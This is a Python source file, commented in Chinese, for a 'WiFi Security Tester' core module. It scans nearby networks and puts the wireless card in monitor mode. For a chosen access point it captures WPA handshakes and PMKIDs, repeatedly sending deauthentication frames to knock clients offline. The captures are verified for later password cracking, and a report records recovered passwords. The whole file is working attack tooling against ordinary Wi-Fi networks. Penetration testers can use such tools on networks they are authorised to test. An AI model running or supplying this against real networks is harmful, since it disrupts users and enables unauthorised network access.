"""
WiFi Security Tester - Core Module v2.1
======================================
核心模块：
  - 强化握手包捕获（信道锁定 + PMKID + 多策略）
  - 改进的扫描解析
  - 结果管理
"""
import subprocess
import re
import os
import time
import json
import sys
from dataclasses import dataclass, field
from pathlib import Path


# ─── Color ───────────────────────────────────────────────────────────────────

class _Color:
    BLACK = "\033[90m"; RED = "\033[91m"; GREEN = "\033[92m"
    YELLOW = "\033[93m"; BLUE = "\033[94m"; MAGENTA = "\033[95m"
    CYAN = "\033[96m"; WHITE = "\033[97m"; BOLD = "\033[1m"
    DIM = "\033[2m"; RESET = "\033[0m"
    @staticmethod
    def disable(): os.environ["ANSI_DISABLE"] = "1"
    @classmethod
    def c(cls, c, text):
        return text if os.getenv("ANSI_DISABLE") else f"{c}{text}{cls.RESET}"


# ─── Data classes ─────────────────────────────────────────────────────────────

@dataclass
class Network:
    bssid: str; essid: str; channel: int; rssi: int; encryption: str
    wps_enabled: bool = False; wps_locked: bool = False
    wps_version: str = ""; vendor: str = ""
    pmkid_available: bool = False


@dataclass
class AttackResult:
    method: str; success: bool; bssid: str; essid: str
    password: str = ""; wps_pin: str = ""
    time_elapsed: float = 0.0; error: str = ""
    timestamp: str = field(default_factory=lambda: time.strftime("%Y-%m-%d %H:%M:%S"))


# ─── Interface Manager ─────────────────────────────────────────────────────────

class LinuxInterface:
    """Linux 无线网卡管理器"""

    def __init__(self, interface: str = ""):
        self.interface = interface or self._detect()
        self.monitor_if = f"{self.interface}mon"
        self._is_monitor = False

    def _detect(self) -> str:
        r = subprocess.run(["ip", "link", "show"], capture_output=True, text=True)
        for line in r.stdout.splitlines():
            if "wl" in line.lower() and "UP" in line:
                return line.split(":")[1].strip()
        return "wlan0"

    def enable_monitor(self) -> bool:
        print(f"  [*] 停止现有监听进程...")
        subprocess.run(["airmon-ng", "check", "kill"],
                       capture_output=True, stderr=subprocess.DEVNULL)

        subprocess.run(["ip", "link", "set", self.interface, "down"],
                       capture_output=True)
        subprocess.run(["iw", "dev", self.interface, "set", "type", "monitor"],
                       capture_output=True)
        subprocess.run(["ip", "link", "set", self.interface, "up"],
                       capture_output=True)

        r = subprocess.run(["iw", "dev"], capture_output=True, text=True)
        for line in r.stdout.splitlines():
            if "Interface" in line:
                self.monitor_if = line.strip().split()[-1]
                break

        self._is_monitor = True
        print(f"  [+] 监听模式已启用: {_Color.c(_Color.GREEN, self.monitor_if)}")
        return True

    def disable_monitor(self):
        if self._is_monitor:
            subprocess.run(["ip", "link", "set", self.monitor_if, "down"],
                           capture_output=True)
            subprocess.run(["iw", "dev", self.monitor_if, "set", "type", "managed"],
                           capture_output=True)
            subprocess.run(["ip", "link", "set", self.monitor_if, "up"],
                           capture_output=True)
            self._is_monitor = False
            print(f"  [-] 监听模式已关闭")

    def set_channel(self, channel: int):
        subprocess.run(["iw", "dev", self.monitor_if, "set", "channel", str(channel)],
                       capture_output=True)

    def check_tools(self) -> dict:
        tools = ["airmon-ng", "airodump-ng", "aireplay-ng", "wash",
                 "reaver", "hashcat", "hcxpcaptool", "cowpatty", "wpaclean"]
        return {t: subprocess.run(["which", t], capture_output=True).returncode == 0
                for t in tools}


# ─── Network Scanner ──────────────────────────────────────────────────────────

class NetworkScanner:
    """增强版网络扫描器"""

    def __init__(self, interface: LinuxInterface):
        self.interface = interface
        self.platform = sys.platform

    def scan(self, timeout: int = 15) -> list[Network]:
        if self.platform == "win32":
            return self._scan_windows()
        return self._scan_linux(timeout)

    def _scan_linux(self, timeout: int = 15) -> list[Network]:
        out_file = f"scan_{int(time.time())}"
        print(f"  [*] 正在扫描 {timeout} 秒...")

        cmd = [
            "airodump-ng", self.interface.monitor_if,
            "-a", "--wps", "--output-format", "csv", "-w", out_file,
            "--manufacturer"
        ]
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)

        time.sleep(timeout)
        proc.terminate()
        proc.wait()

        networks = []
        csv_file = f"{out_file}-01.csv"
        try:
            with open(csv_file, "r", errors="ignore") as f:
                for line in f:
                    if line.startswith("BSSID") or "Station MAC" in line or not line.strip():
                        continue
                    parts = [p.strip() for p in line.split(",")]
                    if len(parts) < 15:
                        continue
                    try:
                        bssid = parts[0]
                        if bssid.count(":") != 5:
                            continue
                        ch_str = parts[3].strip()
                        channel = int(ch_str) if ch_str.lstrip("-").isdigit() else 0
                        rssi_str = parts[8].strip().lstrip("-")
                        rssi = (100 + int(rssi_str)) if rssi_str.isdigit() else 0
                        essid = parts[13].strip().strip('"') if len(parts) > 13 and parts[13].strip() else "<Hidden>"
                        enc = parts[5].strip() if len(parts) > 5 else ""
                        wps = parts[12].strip() == "1" if len(parts) > 12 else False

                        networks.append(Network(
                            bssid=bssid, essid=essid, channel=channel,
                            rssi=rssi, encryption=enc, wps_enabled=wps
                        ))
                    except (ValueError, IndexError):
                        continue
        except FileNotFoundError:
            pass

        try:
            os.remove(csv_file)
        except OSError:
            pass

        return networks


# ─── Handshake Capture ────────────────────────────────────────────────────────

class HandshakeCapture:
    """强化版握手包捕获 — 支持 PMKID + 传统握手"""

    def __init__(self, interface: LinuxInterface, bssid: str, channel: int, essid: str):
        self.interface = interface
        self.bssid = bssid
        self.channel = channel
        self.essid = essid
        self.cap_file = f"capture_{bssid.replace(':', '')}_{int(time.time())}"
        self.pmkid_file = f"pmkid_{bssid.replace(':', '')}_{int(time.time())}.16800"
        self.handshake_ok = False
        self.pmkid_ok = False

    def capture(self, timeout: int = 180) -> tuple[bool, bool]:
        """返回 (handshake_ok, pmkid_ok)"""
        print(f"\n  [*] 目标: {self.essid} ({self.bssid})")
        print(f"  [*] 信道: {self.channel}")
        print(f"  [*] 超时: {timeout}秒")
        print(f"  [*] 输出: {self.cap_file}.cap + {self.pmkid_file}")

        # 锁定信道
        self.interface.set_channel(self.channel)
        time.sleep(1)

        # 启动 airodump（同时捕获 PMKID + 握手）
        sniff = subprocess.Popen([
            "airodump-ng", self.interface.monitor_if,
            "--bssid", self.bssid,
            "-c", str(self.channel),
            "-w", self.cap_file,
            "--output-format", "pcap,csv",
            "--essid", self.essid,
        ], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)

        print(f"\n  [*] 等待握手包和 PMKID...")
        start = time.time()
        last_check_time = start
        last_pmkid_check = start
        last_deauth_time = start

        while time.time() - start < timeout:
            now = time.time()

            # 每 3 秒检查一次握手
            if now - last_check_time >= 3:
                last_check_time = now
                if self._check_handshake():
                    self.handshake_ok = True
                    print(f"\n  [+] {_Color.c(_Color.GREEN, '★ WPA 握手包捕获成功！')}")
                    sniff.terminate()
                    sniff.wait()
                    return self.handshake_ok, self.pmkid_ok

            # 每 5 秒检查一次 PMKID
            if now - last_pmkid_check >= 5:
                last_pmkid_check = now
                if self._check_pmkid():
                    self.pmkid_ok = True
                    print(f"\n  [+] {_Color.c(_Color.GREEN, '★ PMKID 捕获成功！')} (无需客户端)")

            # 每 15 秒 deauth 一次（强制客户端重连）
            if now - last_deauth_time >= 15:
                last_deauth_time = now
                self._send_deauth(count=5)
                elapsed = int(now - start)
                print(f"  [*] Deauth 已发送 | 已等待: {elapsed}s   ", end="\r")

            time.sleep(0.5)  # 避免 CPU 忙轮询

        sniff.terminate()
        sniff.wait()

        if not self.handshake_ok and not self.pmkid_ok:
            print(f"\n  [-] 捕获超时，未获取到 PMKID 或握手包")
            print(f"  [!] 建议：靠近路由器、确保有客户端连接、使用信号强的外置网卡")

        return self.handshake_ok, self.pmkid_ok

    def _check_pmkid(self) -> bool:
        """检查是否捕获到 PMKID"""
        # 优先检查 .16800 文件（hcxdumptool 直接输出格式）
        hcx_files = list(Path(".").glob("*.16800"))
        for f in hcx_files:
            if f.stat().st_size > 0:
                self.pmkid_ok = True
                return True

        # 用 hcxpcaptool 检查 cap 文件中的 PMKID
        cap_files = list(Path(".").glob(f"{self.cap_file}*.cap"))
        if not cap_files:
            return False

        result = subprocess.run(
            ["hcxpcaptool", "-o", "/dev/null", "-t", "5", str(cap_files[0])],
            capture_output=True, text=True
        )
        if result.returncode == 0:
            combined = result.stdout + result.stderr
            bssid_short = self.bssid.replace(":", "").lower()[:16]
            if "PMKID" in combined and bssid_short in combined.replace(":", "").lower():
                return True
        return False

    def _check_handshake(self) -> bool:
        """检查握手包（使用 cowpatty 验证）"""
        cap_files = list(Path(".").glob(f"{self.cap_file}*.cap"))
        if not cap_files:
            return False

        cap_path = str(cap_files[0])

        # 先用 wpaclean 清理（去除无关帧）
        clean = cap_path.replace(".cap", "_clean.cap")
        subprocess.run(["wpaclean", clean, cap_path],
                       capture_output=True, stderr=subprocess.DEVNULL)

        check_file = clean if Path(clean).exists() else cap_path

        result = subprocess.run(
            ["cowpatty", "-r", check_file, "-c"],
            capture_output=True, text=True
        )
        if result.returncode == 0 and "Captured" in result.stdout:
            return True

        # 回退：用 hashcat 验证（更快）
        result2 = subprocess.run(
            ["hashcat", "--example-hashes", "-m", "2500"],
            capture_output=True, text=True
        )
        # 检查 aircrack 输出
        result3 = subprocess.run(
            ["aircrack-ng", cap_path],
            capture_output=True, text=True
        )
        for line in result3.stdout.splitlines():
            if "Handshake" in line and "WPA" in line:
                return True
        return False

    def _send_deauth(self, count: int = 5):
        subprocess.run([
            "aireplay-ng", "--deauth", str(count),
            "-a", self.bssid, self.interface.monitor_if
        ], capture_output=True, stderr=subprocess.DEVNULL)

    def get_capture_info(self) -> dict:
        return {
            "cap_file": list(Path(".").glob(f"{self.cap_file}*.cap")),
            "pmkid_file": list(Path(".").glob(f"{self.pmkid_file}")) +
                          list(Path(".").glob("*.16800")),
            "handshake_ok": self.handshake_ok,
            "pmkid_ok": self.pmkid_ok,
        }


# ─── Result Reporter ───────────────────────────────────────────────────────────

class ResultReporter:
    def __init__(self):
        self.results: list[AttackResult] = []
        self.report_file = f"wifi_security_report_{int(time.time())}.json"

    def add(self, result: AttackResult):
        self.results.append(result)

    def save(self):
        data = {
            "summary": {
                "total": len(self.results),
                "success": sum(1 for r in self.results if r.success),
                "failed": sum(1 for r in self.results if not r.success),
                "generated_at": time.strftime("%Y-%m-%d %H:%M:%S")
            },
            "results": [vars(r) for r in self.results]
        }
        with open(self.report_file, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2, ensure_ascii=False)
        print(f"  [+] 报告已保存: {self.report_file}")

    def print_summary(self):
        print(f"\n{_Color.c(_Color.BOLD, '═══ 测试摘要 ═══')}")
        print(f"  总测试: {len(self.results)}  |  "
              f"成功: {_Color.c(_Color.GREEN, str(sum(1 for r in self.results if r.success)))}  |  "
              f"失败: {_Color.c(_Color.RED, str(sum(1 for r in self.results if not r.success)))}")
        for r in self.results:
            icon = _Color.c(_Color.GREEN, "✓") if r.success else _Color.c(_Color.RED, "✗")
            print(f"\n  {icon} [{r.method}] {r.essid or r.bssid}")
            if r.success and r.password:
                print(f"     密码: {_Color.c(_Color.BOLD + _Color.GREEN, r.password)}")
            elif r.error:
                print(f"     原因: {r.error}")


# ─── Exports ──────────────────────────────────────────────────────────────────
Color = _Color
